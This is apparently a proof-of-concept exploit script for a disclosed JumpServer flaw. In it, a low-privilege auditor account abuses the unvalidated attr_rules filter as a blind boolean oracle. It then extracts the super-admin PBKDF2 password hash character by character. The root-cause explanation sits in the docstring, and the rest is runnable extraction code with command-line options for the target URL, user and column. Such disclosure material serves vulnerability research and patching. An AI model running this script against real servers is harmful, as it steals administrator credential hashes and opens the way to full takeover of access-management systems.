#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — `attr_rules` ORM field-name/lookup injection: a low-privilege user with
only `users.view_user` blind-exfiltrates the super-admin password hash (and other
serializer-hidden columns) via a boolean/regex oracle on /api/v1/users/users/.

CWE-89 (SQL/ORM Injection via field name) + CWE-863 (Incorrect Authorization) leading to
CWE-522 (Insufficiently Protected Credentials).

Dynamically verified on official jumpserver/jms_all:v4.10.16: a non-superuser holding
users.view_user recovered the admin PBKDF2 password hash character-by-character, while
the UserSerializer never returns the password field.

ROOT CAUSE
AttrRulesFilterBackend (apps/common/drf/filters.py) base64+json-decodes the `attr_rules`
query param and passes attacker-controlled attr `name` and `match` into
Q(**{f"{name}__{match}": value}) (apps/common/db/fields.py _get_filter_attrs_qs), with no
field allowlist. `name` may be any column (e.g. `password`) or a Django `__` relation
traversal; `match` may be `startswith`/`regex`/etc. The filtered queryset.filter(q) yields
a boolean oracle over columns the serializer never exposes.

PRECONDITION
The attacker holds `users.view_user` (the built-in SystemAuditor/Auditor role, or any
custom role granting it). The default lowest `User` role only has `match_user` and gets
403 on this list endpoint. Plaintext columns like `password` (the PBKDF2 hash) are
readable; encrypted columns (AccessKey.secret, otp_secret_key, private_key) return
ciphertext and are not directly usable.

AUTH: AccessKey (HTTP Signature) of the auditor-level user.

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_04_attr_rules_hash_leak.py http://<target> \
        --key <auditor_access_key_id> --secret <auditor_access_key_secret> \
        [--target-user admin] [--column password] [--maxlen 90]
"""
import argparse
import base64
import datetime
import json
import string

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org,
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def oracle(s, base, akey, asecret, org, target_user, column, prefix):
    """Return True iff target_user's `column` starts with `prefix`."""
    attrs = [{"name": "username", "match": "exact", "value": target_user},
             {"name": column, "match": "startswith", "value": prefix}]
    b = base64.urlsafe_b64encode(json.dumps({"type": "attrs", "attrs": attrs}).encode()).decode()
    r = s.get(base + "/api/v1/users/users/?attr_rules=" + b,
              auth=auth(akey, asecret), headers=headers(org), timeout=15)
    try:
        j = r.json()
        rows = j if isinstance(j, list) else j.get("results", [])
        return len(rows) > 0
    except Exception:
        return False


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002")
    ap.add_argument("--target-user", default="admin")
    ap.add_argument("--column", default="password")
    ap.add_argument("--maxlen", type=int, default=90)
    args = ap.parse_args()
    B = args.base_url.rstrip("/")
    s = requests.Session(); s.verify = False

    prof = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                 headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s" % (prof.get("username"), prof.get("is_superuser")))

    # sanity: oracle distinguishes correct vs wrong prefix
    charset = string.ascii_letters + string.digits + "+/$=._-"
    known = ""
    print("[*] blind-extracting %s.%s ..." % (args.target_user, args.column))
    while len(known) < args.maxlen:
        found = None
        for c in charset:
            if oracle(s, B, args.key, args.secret, args.org, args.target_user, args.column, known + c):
                known = known + c; found = c; break
        if found is None:
            break
    print("[+] LEAKED %s.%s = %s" % (args.target_user, args.column, known))
    if args.column == "password" and known.startswith("pbkdf2"):
        print("[+] Recovered the super-admin PBKDF2 password hash via a low-priv user "
              "(offline-crackable; a weak/default admin password => full takeover).")


if __name__ == "__main__":
    main()
